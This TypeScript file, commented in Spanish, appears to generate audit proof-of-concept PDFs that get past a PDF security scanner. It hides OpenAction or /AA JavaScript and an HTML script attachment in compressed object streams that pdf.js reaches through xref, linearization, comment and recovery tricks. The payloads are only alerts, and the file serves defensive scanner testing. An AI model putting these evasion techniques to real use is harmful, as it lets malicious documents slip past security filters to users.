import zlib from "node:zlib";

/**
 * Generadores de las siete PoC de la verificación independiente de la ronda 3 de D8 (H1-ter). Cada PDF lleva contenido activo
 * (OpenAction JavaScript, /AA o un adjunto HTML) dentro de un flujo de objetos Flate que un lector (pdf.js 6.5.438) localiza por una
 * xref que el escáner no seguía, y el texto plano del archivo no contiene ningún nombre activo:
 *  - a1-linearized: PDF linealizado; el lector empieza en la xref de primera página, tras el `endobj` del diccionario /Linearized.
 *  - lin-comment / lin-array / lin-aa / lin-attach: lo mismo, con el ObjStm escondido en un COMENTARIO o dentro de un ARRAY, y con
 *    /OpenAction, /AA de documento o un adjunto (/EmbeddedFiles + /EF).
 *  - A2: tabla clásica con /XRefStm cuyo flujo lleva un /Prev que solo el lector sigue.
 *  - A3: un comentario tras `startxref` (el lector lee «%» -> 0 y toma otra xref).
 * Los generadores son deterministas (la búsqueda de un Deflate sin ciertos bytes es por fuerza bruta con un contador).
 */
const L = (s: string): Buffer => Buffer.from(s, "latin1");
const z = (s: string | Buffer): Buffer => zlib.deflateSync(typeof s === "string" ? L(s) : s);
const row = (t: number, a: number, b: number): Buffer => Buffer.from([t, (a >>> 24) & 255, (a >>> 16) & 255, (a >>> 8) & 255, a & 255, (b >>> 8) & 255, b & 255]);

function objStmText(objs: Array<[number, string]>): { text: string; first: number; n: number } {
  let body = "";
  const hdr: string[] = [];
  for (const [n, t] of objs) {
    hdr.push(`${n} ${body.length}`);
    body += t + "\n";
  }
  const head = hdr.join(" ") + "\n";
  return { text: head + body, first: head.length, n: objs.length };
}

type XEntry = { free?: boolean; off?: number };
function classicXref(entries: Map<number, XEntry>): string {
  const nums = [...entries.keys()].sort((a, b) => a - b);
  let s = "xref\n";
  let i = 0;
  while (i < nums.length) {
    let j = i;
    while (j + 1 < nums.length && nums[j + 1] === nums[j]! + 1) j++;
    s += `${nums[i]} ${j - i + 1}\n`;
    for (let k = i; k <= j; k++) {
      const e = entries.get(nums[k]!)!;
      s += e.free ? `${String(0).padStart(10, "0")} 65535 f \n` : `${String(e.off).padStart(10, "0")} 00000 n \n`;
    }
    i = j + 1;
  }
  return s;
}

function brute(make: (i: number) => string, ok: (d: Buffer) => boolean, max = 200000): { data: Buffer; i: number } {
  for (let i = 0; i < max; i++) {
    const d = z(make(i));
    if (ok(d)) return { data: d, i };
  }
  throw new Error("brute: sin suerte");
}

/** Deflate apto para ir tal cual en un primer nivel (sin «(», sin «<<», sin «stream»). */
const topOk = (d: Buffer): boolean => !d.includes(0x28) && !d.includes(L("<<")) && !d.includes(L("stream"));
/** Deflate apto para ir dentro de un array (sin delimitadores ni «%», sin «stream»). */
const arrOk = (d: Buffer): boolean => [0x28, 0x29, 0x3c, 0x3e, 0x5b, 0x5d, 0x7b, 0x7d, 0x25].every((c) => !d.includes(c)) && !d.includes(L("stream"));

const JS = "app.alert(1)";
const CAT = (i: number): string => `<< /Type /Catalog /Pages 4 0 R /OpenAction << /S /JavaScript /JS (${JS}) >> /Pad ${i} >>`;
const PAGES = "4 0 obj\n<< /Type /Pages /Kids [5 0 R] /Count 1 >>\nendobj\n";
const PAGE = "5 0 obj\n<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] >>\nendobj\n";
const HEADER = "%PDF-1.7\n%\xe2\xe3\xcf\xd3\n";

class Out {
  parts: Buffer[] = [];
  n = 0;
  off: Record<number, number> = {};
  constructor(header = HEADER) {
    this.push(header);
  }
  push(b: string | Buffer): this {
    const buf = typeof b === "string" ? L(b) : b;
    this.parts.push(buf);
    this.n += buf.length;
    return this;
  }
  buf(): Buffer {
    return Buffer.concat(this.parts);
  }
}

const xrefStream = (num: number, extra: string, rows: Buffer): string => `${num} 0 obj\n<< /Type /XRef /W [1 4 2] ${extra} /Filter /FlateDecode /Length ${rows.length} >>\nstream\n`;

/** A1: linealizado; ObjStm con el Catalog activo escondido en un comentario; la xref de primera página (flujo Flate) solo la lee el lector. */
export function buildA1(): Buffer {
  const font = "/Resources << /Font << /F1 << /Type /Font /Subtype /Type1 /BaseFont /Helvetica >> >> >>";
  const { data } = brute((i) => objStmText([[3, `<< /Type /Catalog /Pages 4 0 R /OpenAction << /S /JavaScript /JS (${JS}) >> /Pad ${i} >>`]]).text, (d) => !d.includes(0x28) && !d.includes(L("<<")) && !d.includes(L("stream")));
  const os = objStmText([[3, "x"]]);
  const content4 = "BT /F1 24 Tf 20 100 Td (READER-XREF) Tj ET";
  const content9 = "BT /F1 24 Tf 20 100 Td (SCANNER-XREF) Tj ET";
  let lin = 0;
  for (let pass = 0; pass < 4; pass++) {
    const o = new Out();
    o.off[1] = o.n;
    o.push(`1 0 obj\n<< /Linearized 1 /L ${String(lin).padStart(8, "0")} /H [ 100 100 ] /O 5 /E 100 /N 1 /T 100 >>\nendobj\n`);
    const firstXrefAt = o.n;
    const build = (rowsBuf: Buffer) => `6 0 obj\n<< /Type /XRef /Size 11 /W [1 4 2] /Root 3 0 R /Filter /FlateDecode /Length ${rowsBuf.length} >>\nstream\n`;
    const after = (xr: Buffer) => firstXrefAt + L(build(xr)).length + xr.length + L("\nendstream\nendobj\n").length;
    let xr = z(Buffer.alloc(77));
    let stable = false;
    let offs: Record<number, number> = {};
    for (let k = 0; k < 6 && !stable; k++) {
      let p = after(xr);
      offs = {};
      const hidHead = `%2 0 obj << /Type /ObjStm /N 1 /First ${os.first} /Filter /FlateDecode /Length ${data.length} >>stream\n`;
      offs[2] = p + 1;
      p += L(hidHead).length + data.length + L("\nendstream\nendobj\n").length;
      offs[4] = p;
      p += L("4 0 obj\n<< /Type /Pages /Kids [5 0 R] /Count 1 >>\nendobj\n").length;
      offs[5] = p;
      p += L(`5 0 obj\n<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] /Contents 10 0 R ${font} >>\nendobj\n`).length;
      offs[10] = p;
      const rows: Buffer[] = [];
      for (let i = 0; i < 11; i++) {
        if (i === 0) rows.push(row(0, 0, 65535));
        else if (i === 1) rows.push(row(1, o.off[1]!, 0));
        else if (i === 3) rows.push(row(2, 2, 0));
        else if (i === 6) rows.push(row(1, firstXrefAt, 0));
        else if (offs[i] !== undefined) rows.push(row(1, offs[i]!, 0));
        else rows.push(row(0, 0, 0));
      }
      const nx = z(Buffer.concat(rows));
      stable = nx.equals(xr);
      xr = nx;
    }
    o.off[6] = firstXrefAt;
    o.push(build(xr)).push(xr).push("\nendstream\nendobj\n");
    o.push(`%2 0 obj << /Type /ObjStm /N 1 /First ${os.first} /Filter /FlateDecode /Length ${data.length} >>stream\n`).push(data).push("\nendstream\nendobj\n");
    o.off[4] = o.n;
    o.push("4 0 obj\n<< /Type /Pages /Kids [5 0 R] /Count 1 >>\nendobj\n");
    o.off[5] = o.n;
    o.push(`5 0 obj\n<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] /Contents 10 0 R ${font} >>\nendobj\n`);
    o.off[10] = o.n;
    o.push(`10 0 obj\n<< /Length ${content4.length} >>\nstream\n${content4}\nendstream\nendobj\n`);
    if (o.off[4] !== offs[4] || o.off[10] !== offs[10]) throw new Error("desplazamientos no cuadran");
    o.off[7] = o.n;
    o.push("7 0 obj\n<< /Type /Catalog /Pages 8 0 R >>\nendobj\n");
    o.off[8] = o.n;
    o.push("8 0 obj\n<< /Type /Pages /Kids [9 0 R] /Count 1 >>\nendobj\n");
    o.off[9] = o.n;
    o.push(`9 0 obj\n<< /Type /Page /Parent 8 0 R /MediaBox [0 0 300 200] /Contents 11 0 R ${font} >>\nendobj\n`);
    o.off[11] = o.n;
    o.push(`11 0 obj\n<< /Length ${content9.length} >>\nstream\n${content9}\nendstream\nendobj\n`);
    const xrefAt = o.n;
    const m = new Map<number, XEntry>([[0, { free: true }]]);
    for (const k of [1, 4, 5, 6, 7, 8, 9, 10, 11]) m.set(k, { off: o.off[k] });
    o.push(classicXref(m)).push(`trailer\n<< /Size 12 /Root 7 0 R >>\nstartxref\n${xrefAt}\n%%EOF\n`);
    const b = o.buf();
    if (b.length === lin) return b;
    lin = b.length;
  }
  throw new Error("/L no converge");
}

/**
 * Linealizado genérico (xref de primera página SIN filtro) con el ObjStm escondido en un comentario («comment») o dentro de un array
 * de un objeto que el escáner lee («array»). `catalogExtra` es lo que lleva el Catalog oculto (por defecto, un /OpenAction JavaScript).
 */
export function buildLin(opts: { hide?: "comment" | "array"; catalogExtra?: string } = {}): Buffer {
  const hide = opts.hide ?? "comment";
  const catalogExtra = opts.catalogExtra ?? "/OpenAction << /S /JavaScript /JS (app.alert(1)) >>";
  const objsFor = (i: number): Array<[number, string]> => [[3, `<< /Type /Catalog /Pages 4 0 R ${catalogExtra} /Pad ${i} >>`]];
  const { data } = brute((i) => objStmText(objsFor(i)).text, hide === "array" ? arrOk : topOk);
  const os = objStmText(objsFor(0));
  const hidHead = `2 0 obj << /Type /ObjStm /N ${os.n} /First ${os.first} /Filter /FlateDecode /Length ${data.length} >>stream\n`;
  const pre = hide === "array" ? "12 0 obj [\n" : "%";
  const post = hide === "array" ? "\nendstream\nendobj\n] endobj\n" : "\nendstream\nendobj\n";
  return linearized(hidHead, data, pre, post, hide === "array");
}

/** Linealizado con el ObjStm oculto en un comentario, con [3 Catalog con /EmbeddedFiles, 8 Filespec] y un flujo visible 9 con un HTML. */
export function buildAttach(): Buffer {
  const objs = (i: number): Array<[number, string]> => [
    [3, `<< /Type /Catalog /Pages 4 0 R /Names << /EmbeddedFiles << /Names [(invoice.html) 8 0 R] >> >> /Pad ${i} >>`],
    [8, "<< /Type /Filespec /F (invoice.html) /UF (invoice.html) /EF << /F 9 0 R >> >>"],
  ];
  const { data, i: seed } = brute((i) => objStmText(objs(i)).text, topOk);
  const os = objStmText(objs(seed));
  const hid = `2 0 obj << /Type /ObjStm /N ${os.n} /First ${os.first} /Filter /FlateDecode /Length ${data.length} >>stream\n`;
  const payload = "<html><script>alert(1)</script></html>";
  const SIZE = 13;
  let Lval = 0;
  for (let pass = 0; pass < 3; pass++) {
    const o = new Out();
    o.off[1] = o.n;
    o.push(`1 0 obj\n<< /Linearized 1 /L ${String(Lval).padStart(8, "0")} /H [ 100 100 ] /O 5 /E 100 /N 1 /T 100 >>\nendobj\n`);
    o.off[6] = o.n;
    const xhead = `6 0 obj\n<< /Type /XRef /Size ${SIZE} /W [1 4 2] /Root 3 0 R /Length ${SIZE * 7} >>\nstream\n`;
    let p = o.n + L(xhead).length + SIZE * 7 + L("\nendstream\nendobj\n").length;
    const at: Record<number, number> = {};
    at[2] = p + 1;
    p += 1 + L(hid).length + data.length + L("\nendstream\nendobj\n").length;
    const s4 = "4 0 obj\n<< /Type /Pages /Kids [5 0 R] /Count 1 >>\nendobj\n";
    const s5 = "5 0 obj\n<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] >>\nendobj\n";
    const s9 = `9 0 obj\n<< /Length ${payload.length} >>\nstream\n${payload}\nendstream\nendobj\n`;
    at[4] = p;
    p += L(s4).length;
    at[5] = p;
    p += L(s5).length;
    at[9] = p;
    const rows: Buffer[] = [];
    for (let i = 0; i < SIZE; i++) {
      if (i === 1) rows.push(row(1, o.off[1]!, 0));
      else if (i === 2) rows.push(row(1, at[2]!, 0));
      else if (i === 3) rows.push(row(2, 2, 0));
      else if (i === 8) rows.push(row(2, 2, 1));
      else if (i === 4 || i === 5 || i === 9) rows.push(row(1, at[i]!, 0));
      else if (i === 6) rows.push(row(1, o.off[6]!, 0));
      else rows.push(row(0, 0, i === 0 ? 65535 : 0));
    }
    o.push(xhead).push(Buffer.concat(rows)).push("\nendstream\nendobj\n");
    o.push("%").push(hid).push(data).push("\nendstream\nendobj\n");
    o.off[4] = o.n;
    o.push(s4);
    o.off[5] = o.n;
    o.push(s5);
    o.off[9] = o.n;
    o.push(s9);
    if (o.off[9] !== at[9]) throw new Error("o9");
    o.off[7] = o.n;
    o.push("7 0 obj\n<< /Type /Catalog /Pages 4 0 R >>\nendobj\n");
    const xAt = o.n;
    o.push(classicXref(new Map<number, XEntry>([[0, { free: true }], [1, { off: o.off[1] }], [4, { off: o.off[4] }], [5, { off: o.off[5] }], [6, { off: o.off[6] }], [7, { off: o.off[7] }], [9, { off: o.off[9] }]])));
    o.push(`trailer\n<< /Size ${SIZE} /Root 7 0 R >>\nstartxref\n${xAt}\n%%EOF\n`);
    const b = o.buf();
    if (b.length === Lval) return b;
    Lval = b.length;
  }
  throw new Error("/L");
}

/** Estructura común de `buildLin`: diccionario /Linearized, xref de primera página sin filtro, el ObjStm oculto y la xref clásica final. */
function linearized(hidHead: string, data: Buffer, pre: string, post: string, inArray: boolean): Buffer {
  const SIZE = 13;
  let Lval = 0;
  for (let pass = 0; pass < 3; pass++) {
    const o = new Out();
    o.off[1] = o.n;
    o.push(`1 0 obj\n<< /Linearized 1 /L ${String(Lval).padStart(8, "0")} /H [ 100 100 ] /O 5 /E 100 /N 1 /T 100 >>\nendobj\n`);
    o.off[6] = o.n;
    const xhead = `6 0 obj\n<< /Type /XRef /Size ${SIZE} /W [1 4 2] /Root 3 0 R /Length ${SIZE * 7} >>\nstream\n`;
    let p = o.n + L(xhead).length + SIZE * 7 + L("\nendstream\nendobj\n").length;
    const at: Record<number, number | undefined> = {};
    at[12] = inArray ? p : undefined;
    at[2] = p + L(pre).length;
    p += L(pre).length + L(hidHead).length + data.length + L(post).length;
    at[4] = p;
    p += L("4 0 obj\n<< /Type /Pages /Kids [5 0 R] /Count 1 >>\nendobj\n").length;
    at[5] = p;
    const rows: Buffer[] = [];
    for (let i = 0; i < SIZE; i++) {
      if (i === 1) rows.push(row(1, o.off[1]!, 0));
      else if (i === 2) rows.push(row(1, at[2]!, 0));
      else if (i === 3) rows.push(row(2, 2, 0));
      else if (i === 4) rows.push(row(1, at[4]!, 0));
      else if (i === 5) rows.push(row(1, at[5]!, 0));
      else if (i === 6) rows.push(row(1, o.off[6]!, 0));
      else if (i === 12 && at[12] !== undefined) rows.push(row(1, at[12], 0));
      else rows.push(row(0, 0, i === 0 ? 65535 : 0));
    }
    o.push(xhead).push(Buffer.concat(rows)).push("\nendstream\nendobj\n");
    if (inArray) o.off[12] = o.n;
    o.push(pre);
    o.off[2] = o.n;
    o.push(hidHead).push(data).push(post);
    if (o.off[2] !== at[2]) throw new Error("o2");
    o.off[4] = o.n;
    o.push("4 0 obj\n<< /Type /Pages /Kids [5 0 R] /Count 1 >>\nendobj\n");
    o.off[5] = o.n;
    o.push("5 0 obj\n<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] >>\nendobj\n");
    o.off[7] = o.n;
    o.push("7 0 obj\n<< /Type /Catalog /Pages 4 0 R >>\nendobj\n");
    const xAt = o.n;
    const m = new Map<number, XEntry>([[0, { free: true }]]);
    for (const k of [1, 4, 5, 6, 7]) m.set(k, { off: o.off[k] });
    if (o.off[12] !== undefined) m.set(12, { off: o.off[12] });
    o.push(classicXref(m)).push(`trailer\n<< /Size ${SIZE} /Root 7 0 R >>\nstartxref\n${xAt}\n%%EOF\n`);
    const b = o.buf();
    if (b.length === Lval) return b;
    Lval = b.length;
  }
  throw new Error("/L");
}

/** A2: tabla clásica con /XRefStm; el flujo del /XRefStm lleva un /Prev (otro flujo de referencias) que el lector sigue y el escáner no seguía. */
export function buildA2(): Buffer {
  const { data } = brute((i) => objStmText([[3, CAT(i)]]).text, topOk);
  const first = objStmText([[3, "x"]]).first;
  const o = new Out();
  o.off[2] = o.n + 1;
  o.push(`%2 0 obj << /Type /ObjStm /N 1 /First ${first} /Filter /FlateDecode /Length ${data.length} >>stream\n`).push(data).push("\nendstream\nendobj\n");
  o.off[4] = o.n;
  o.push(PAGES);
  o.off[5] = o.n;
  o.push(PAGE);
  const q = z(Buffer.concat([row(1, o.off[2]!, 0), row(2, 2, 0)]));
  o.off[7] = o.n;
  o.push(xrefStream(7, "/Size 8 /Index [2 2]", q)).push(q).push("\nendstream\nendobj\n");
  const sAt = o.n;
  const s2 = z(row(1, sAt, 0));
  o.off[6] = sAt;
  o.push(xrefStream(6, `/Size 8 /Index [6 1] /Prev ${o.off[7]}`, s2)).push(s2).push("\nendstream\nendobj\n");
  const cAt = o.n;
  o.push(classicXref(new Map<number, XEntry>([[0, { free: true }], [4, { off: o.off[4] }], [5, { off: o.off[5] }], [7, { off: o.off[7] }]])));
  o.push(`trailer\n<< /Size 8 /Root 3 0 R /XRefStm ${sAt} >>\nstartxref\n${cAt}\n%%EOF\n`);
  return o.buf();
}

/** A3: `startxref` seguido de un comentario: el lector lee «%» (NaN -> 0) y toma el primer objeto del archivo como su xref. */
export function buildA3(): Buffer {
  const { data } = brute((i) => objStmText([[3, CAT(i)]]).text, topOk);
  const first = objStmText([[3, "x"]]).first;
  const o = new Out();
  let rows: Buffer | undefined;
  for (let k = 0; k < 4; k++) {
    const at0 = o.n;
    const head = (r: Buffer) => xrefStream(6, "/Size 8 /Root 3 0 R", r);
    const probe = rows ?? z(Buffer.alloc(56));
    let p = at0 + L(head(probe)).length + probe.length + L("\nendstream\nendobj\n").length;
    const o2 = p + 1;
    p += L(`%2 0 obj << /Type /ObjStm /N 1 /First ${first} /Filter /FlateDecode /Length ${data.length} >>stream\n`).length + data.length + L("\nendstream\nendobj\n").length;
    const o4 = p;
    p += L(PAGES).length;
    const o5 = p;
    const nr = z(Buffer.concat([row(0, 0, 65535), row(0, 0, 0), row(1, o2, 0), row(2, 2, 0), row(1, o4, 0), row(1, o5, 0), row(1, at0, 0), row(0, 0, 0)]));
    if (rows && nr.equals(rows)) break;
    rows = nr;
  }
  o.off[6] = o.n;
  o.push(xrefStream(6, "/Size 8 /Root 3 0 R", rows!)).push(rows!).push("\nendstream\nendobj\n");
  o.off[2] = o.n + 1;
  o.push(`%2 0 obj << /Type /ObjStm /N 1 /First ${first} /Filter /FlateDecode /Length ${data.length} >>stream\n`).push(data).push("\nendstream\nendobj\n");
  o.off[4] = o.n;
  o.push(PAGES);
  o.off[5] = o.n;
  o.push(PAGE);
  o.off[7] = o.n;
  o.push("7 0 obj\n<< /Type /Catalog /Pages 4 0 R >>\nendobj\n");
  const cAt = o.n;
  o.push(classicXref(new Map<number, XEntry>([[0, { free: true }], [4, { off: o.off[4] }], [5, { off: o.off[5] }], [6, { off: o.off[6] }], [7, { off: o.off[7] }]])));
  o.push(`trailer\n<< /Size 8 /Root 7 0 R >>\nstartxref\n%\n${cAt}\n%%EOF\n`);
  return o.buf();
}

/** Las siete PoC, con el nombre que les dio el auditor. */
export const POCS: Array<{ name: string; build: () => Buffer }> = [
  { name: "a1-linearized", build: buildA1 },
  { name: "lin-comment", build: () => buildLin({ hide: "comment" }) },
  { name: "lin-array", build: () => buildLin({ hide: "array" }) },
  { name: "A2", build: buildA2 },
  { name: "A3", build: buildA3 },
  { name: "lin-aa", build: () => buildLin({ catalogExtra: "/AA << /WC << /S /JavaScript /JS (app.alert(2)) >> >>" }) },
  { name: "lin-attach", build: buildAttach },
];

// ── Ronda 5 (H-1, H-2): PoC de la re-auditoría de la ronda 4 ──────────────────────────────────────────────────────────
// Generadores deterministas de los PDF del auditor (los desplazamientos se calculan a mano; el relleno `/Pad` del objeto se busca
// hasta que el Deflate no lleve «obj» ni «stream», para que el escáner de la ronda 4 no lo rechace por casualidad). pdf.js 6.5.438
// ejecuta el OpenAction `app.alert('D8-bypass')` de cada uno (`getJSActions()`), y el texto plano no lleva ningún nombre activo.

const R5_JS = "app.alert('D8-bypass')";
const R5_HEADER = "%PDF-1.7\n%\xe2\xe3\xcf\xd3\n";
/** Deflate sin «obj» ni «stream»: ni cabeceras ni palabras clave que el escáner de la ronda 4 vea por azar. */
const quietDeflate = (build: (pad: number) => Buffer, max = 2000): { data: Buffer; pad: number } => {
  for (let pad = 0; pad < max; pad++) {
    const d = build(pad);
    if (!d.includes(L("obj")) && !d.includes(L("stream"))) return { data: d, pad };
  }
  throw new Error("quietDeflate: sin suerte");
};
const r5Objs = (pad: number): Array<[number, string]> => [
  [3, `<< /Type /Catalog /Pages 4 0 R /OpenAction << /S /JavaScript /JS (${R5_JS}) >> /Pad ${pad} >>`],
  [4, "<< /Type /Pages /Kids [5 0 R] /Count 1 >>"],
  [5, "<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] >>"],
];
const r5Classic = (entries: Record<number, number>, size: number): string => {
  let s = `xref\n0 ${size}\n`;
  for (let i = 0; i < size; i++) s += entries[i] !== undefined ? `${String(entries[i]).padStart(10, "0")} 00000 n \n` : `0000000000 ${i === 0 ? 65535 : "00000"} f \n`;
  return s;
};

/** Segundo número de la cabecera escondida: todas las formas que el lector de números de pdf.js lee como un entero. */
export const HIDDEN_GENS = ["-0", "+0", "0.0", "0.", "0-", "-"] as const;

/**
 * H-1: el ObjStm Flate `2 <gen> obj` va DENTRO de los datos crudos de un flujo sin filtro (6). El lector llega a él por un flujo de
 * referencias SIN `/Type /XRef` (objeto 1, el primero del cuerpo) que el escáner no sigue:
 *  - `ff` / `nul`: tras `startxref` hay un salto de página o un NUL; pdf.js solo cuenta espacio, tab, CR y LF como blanco, lee NaN, parte
 *    de 0 y toma el objeto 1 como xref;
 *  - `lin`: el objeto 1 es también un diccionario /Linearized colocado tras 1100 bytes de comentario (el escáner solo lo busca en el
 *    primer kilobyte; pdf.js lo analiza donde esté y, sin `endobj` en el primer kilobyte, parte de 0);
 *  - `lf` (control): `startxref` con un salto de línea normal; el lector sigue la tabla clásica y no ve el ObjStm.
 */
export function buildHidden(mode: "ff" | "nul" | "lin" | "lf", gen = "-0"): Buffer {
  const { data, pad } = quietDeflate((p) => z(objStmText(r5Objs(p)).text));
  const os = objStmText(r5Objs(pad));
  const hidden = `2 ${gen} obj\n<< /Type /ObjStm /N ${os.n} /First ${os.first} /Filter /FlateDecode /Length ${data.length} >>\nstream\n`;
  const hiddenBuf = Buffer.concat([L(hidden), data, L("\nendstream\nendobj\n")]);
  let len = 0;
  for (let pass = 0; pass < 4; pass++) {
    const o = new Out(R5_HEADER);
    if (mode === "lin") o.push("%" + "A".repeat(1100) + "\n");
    const linKeys = mode === "lin" ? `/Linearized 1 /L ${String(len).padStart(8, "0")} /H [1 1] /O 5 /E 1 /N 1 /T 1 ` : "";
    const d1 = `1 0 obj\n<< ${linKeys}/W [1 4 2] /Index [2 4] /Size 6 /Root 3 0 R /Length 28 >>\nstream\n`;
    o.off[1] = o.n;
    const afterObj1 = o.n + L(d1).length + 28 + L("\nendstream\nendobj\n").length;
    const s6 = `6 0 obj\n<< /Length ${hiddenBuf.length} >>\nstream\n`;
    const zAt = afterObj1 + L(s6).length;
    o.push(d1).push(Buffer.concat([row(1, zAt, 0), row(2, 2, 0), row(2, 2, 1), row(2, 2, 2)])).push("\nendstream\nendobj\n");
    o.off[6] = o.n;
    o.push(s6);
    if (o.n !== zAt) throw new Error("zAt");
    o.push(hiddenBuf).push("\nendstream\nendobj\n");
    o.off[7] = o.n;
    o.push("7 0 obj\n<< /Type /Catalog /Pages 8 0 R >>\nendobj\n");
    o.off[8] = o.n;
    o.push("8 0 obj\n<< /Type /Pages /Kids [9 0 R] /Count 1 >>\nendobj\n");
    o.off[9] = o.n;
    o.push("9 0 obj\n<< /Type /Page /Parent 8 0 R /MediaBox [0 0 300 200] >>\nendobj\n");
    const xAt = o.n;
    o.push(r5Classic({ 1: o.off[1]!, 6: o.off[6]!, 7: o.off[7]!, 8: o.off[8]!, 9: o.off[9]! }, 10));
    const sep = mode === "ff" ? "\f" : mode === "nul" ? "\0" : "";
    o.push(`trailer\n<< /Size 10 /Root 7 0 R >>\nstartxref\n${sep}${xAt}\n%%EOF\n`);
    const b = o.buf();
    if (mode !== "lin" || b.length === len) return b;
    len = b.length;
  }
  throw new Error("/L no converge");
}

/**
 * H-2: el Catalog activo vive en un ObjStm (7) que es a su vez un flujo Flate DENTRO del ObjStm 2 (pdf.js analiza flujos dentro de un
 * flujo de objetos). La xref (flujo, startxref normal) lista el objeto 7 dos veces: primero comprimido en 2 (la fila que usa pdf.js,
 * que se queda con la primera) y después como un ObjStm sin filtro inocuo que el escáner sí valida (guarda todas las filas).
 */
export function buildNested(): Buffer {
  const { data: innerData, pad } = quietDeflate((p) => z(objStmText(r5Objs(p)).text));
  const inner = objStmText(r5Objs(pad));
  const innerObj = Buffer.concat([L(`<< /Type /ObjStm /N ${inner.n} /First ${inner.first} /Filter /FlateDecode /Length ${innerData.length} >>\nstream\n`), innerData, L("\nendstream")]);
  const outerHead = L("7 0\n");
  const outerData = quietDeflate((p) => z(Buffer.concat([outerHead, innerObj, L(`\n% ${p}\n`)]))).data;
  const o = new Out(R5_HEADER);
  o.off[2] = o.n;
  o.push(`2 0 obj\n<< /Type /ObjStm /N 1 /First ${outerHead.length} /Filter /FlateDecode /Length ${outerData.length} >>\nstream\n`).push(outerData).push("\nendstream\nendobj\n");
  const dec = objStmText([
    [3, "<< /Type /Catalog /Pages 4 0 R >>"],
    [4, "<< /Type /Pages /Kids [5 0 R] /Count 1 >>"],
    [5, "<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] >>"],
  ]);
  o.off[7] = o.n;
  o.push(`7 0 obj\n<< /Type /ObjStm /N 3 /First ${dec.first} /Length ${dec.text.length} >>\nstream\n${dec.text}\nendstream\nendobj\n`);
  o.off[8] = o.n;
  o.push("8 0 obj\n<< /Type /Pages /Kids [9 0 R] /Count 1 >>\nendobj\n");
  o.off[9] = o.n;
  o.push("9 0 obj\n<< /Type /Page /Parent 8 0 R /MediaBox [0 0 300 200] >>\nendobj\n");
  o.off[10] = o.n;
  const rows: Buffer[] = [];
  for (let i = 0; i <= 10; i++) {
    if (i === 0) rows.push(row(0, 0, 65535));
    else if (i === 2) rows.push(row(1, o.off[2]!, 0));
    else if (i === 3) rows.push(row(2, 7, 0));
    else if (i === 4) rows.push(row(2, 7, 1));
    else if (i === 5) rows.push(row(2, 7, 2));
    else if (i === 7) rows.push(row(2, 2, 0));
    else if (i === 8 || i === 9 || i === 10) rows.push(row(1, o.off[i]!, 0));
    else rows.push(row(0, 0, 0));
  }
  rows.push(row(1, o.off[7]!, 0)); // la segunda fila del objeto 7 (el señuelo sin comprimir)
  const xr = Buffer.concat(rows);
  o.push(`10 0 obj\n<< /Type /XRef /Size 11 /Index [0 11 7 1] /W [1 4 2] /Root 3 0 R /Length ${xr.length} >>\nstream\n`).push(xr).push("\nendstream\nendobj\n");
  o.push(`startxref\n${o.off[10]}\n%%EOF\n`);
  return o.buf();
}

/**
 * H-1 (recuperación): la xref de la cadena (objeto 10) lleva UNA fila de tipo 3; el escáner la ignoraba y pdf.js descarta la sección
 * entera, no tiene trailer y reconstruye. En la reconstrucción cualquier objeto que mencione `/XRef` seguido de un byte menor que 64
 * (aquí el 5, con `/Kind /XRef`, sin `/Type /XRef`) pasa a ser un flujo de referencias y su diccionario el trailer.
 */
export function buildRecovery(): Buffer {
  const { data, pad } = quietDeflate((p) =>
    z(
      objStmText([
        [3, `<< /Type /Catalog /Pages 4 0 R /OpenAction << /S /JavaScript /JS (${R5_JS}) >> /Pad ${p} >>`],
        [4, "<< /Type /Pages /Kids [12 0 R] /Count 1 >>"],
        [12, "<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] >>"],
      ]).text,
    ),
  );
  const real = objStmText([
    [3, `<< /Type /Catalog /Pages 4 0 R /OpenAction << /S /JavaScript /JS (${R5_JS}) >> /Pad ${pad} >>`],
    [4, "<< /Type /Pages /Kids [12 0 R] /Count 1 >>"],
    [12, "<< /Type /Page /Parent 4 0 R /MediaBox [0 0 300 200] >>"],
  ]);
  const hiddenBuf = Buffer.concat([L(`2 -0 obj\n<< /Type /ObjStm /N 3 /First ${real.first} /Filter /FlateDecode /Length ${data.length} >>\nstream\n`), data, L("\nendstream\nendobj\n")]);
  const o = new Out(R5_HEADER);
  const s6 = `6 0 obj\n<< /Length ${hiddenBuf.length} >>\nstream\n`;
  o.off[6] = o.n;
  const zAt = o.n + L(s6).length;
  o.push(s6).push(hiddenBuf).push("\nendstream\nendobj\n");
  const r5 = Buffer.concat([row(1, zAt, 0), row(2, 2, 0), row(2, 2, 1), row(2, 2, 2)]);
  o.off[5] = o.n;
  o.push(`5 0 obj\n<< /Kind /XRef /W [1 4 2] /Index [2 3 12 1] /Size 13 /Root 3 0 R /Length ${r5.length} >>\nstream\n`).push(r5).push("\nendstream\nendobj\n");
  o.off[7] = o.n;
  o.push("7 0 obj\n<< /Type /Catalog /Pages 8 0 R >>\nendobj\n");
  o.off[8] = o.n;
  o.push("8 0 obj\n<< /Type /Pages /Kids [9 0 R] /Count 1 >>\nendobj\n");
  o.off[9] = o.n;
  o.push("9 0 obj\n<< /Type /Page /Parent 8 0 R /MediaBox [0 0 300 200] >>\nendobj\n");
  o.off[10] = o.n;
  const rows: Buffer[] = [row(3, 0, 0)]; // objeto 0 de tipo 3: el escáner lo ignoraba, pdf.js descarta la sección
  for (let i = 1; i <= 10; i++) rows.push([5, 6, 7, 8, 9, 10].includes(i) ? row(1, o.off[i]!, 0) : row(0, 0, 0));
  const xr = Buffer.concat(rows);
  o.push(`10 0 obj\n<< /Type /XRef /Size 11 /W [1 4 2] /Root 7 0 R /Length ${xr.length} >>\nstream\n`).push(xr).push("\nendstream\nendobj\n");
  o.push(`startxref\n${o.off[10]}\n%%EOF\n`);
  return o.buf();
}
